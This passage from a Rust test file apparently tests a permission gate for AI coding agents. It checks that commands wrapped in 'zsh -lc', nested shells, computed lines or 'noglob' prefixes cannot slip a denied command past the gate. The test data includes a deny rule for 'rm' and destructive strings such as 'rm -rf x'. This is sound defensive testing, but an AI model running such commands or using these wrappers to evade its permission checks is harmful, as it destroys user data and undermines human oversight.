            "{cmd:?}"
        );
    }
    let _ = std::fs::remove_dir_all(&d);
}

/// Whole-unit M3: Codex on macOS runs each line as `zsh -lc LINE`; it gets
/// the verdict the line itself gets, with a deny rule in bypass too, and a
/// zsh nested deeper or around a computed line still asks.
#[test]
fn r_perm_1_codex_s_login_zsh_is_judged_as_its_line() {
    let d = repo("zsh-lc");
    let p = policy(
        &d,
        &[(Kind::Deny, "Bash(rm:*)"), (Kind::Allow, "Bash(npm test)")],
    );
    for (line, want) in [
        ("npm test", ['Y', 'Y']),
        ("rm -rf x", ['N', 'N']),
        ("ls # x", ['?', '?']),
        ("noglob rm -rf x", ['?', '?']),
    ] {
        for (i, m) in [PermissionMode::Default, PermissionMode::BypassPermissions]
            .into_iter()
            .enumerate()
        {
            let plain = letter(&gate(&p, m).verdict(&bash(line)));
            let wrapped =
                letter(&gate(&p, m).verdict(&bash(&format!("zsh -lc {}", super::quote(line)))));
            assert_eq!((plain, wrapped), (want[i], want[i]), "{line:?} in {m:?}");
        }
    }
    for cmd in [
        "bash -c \"zsh -lc 'npm test'\"",
        "zsh -lc \"$CMD\"",
        "zsh -lc 'npm test' > out",
        "zsh -c 'zsh -lc ls'",
        "zsh -c 'npm test'",
    ] {
        assert_eq!(
            letter(&gate(&p, PermissionMode::BypassPermissions).verdict(&bash(cmd))),
            '?',
            "{cmd:?}"
        );
    }
    let _ = std::fs::remove_dir_all(&d);
}
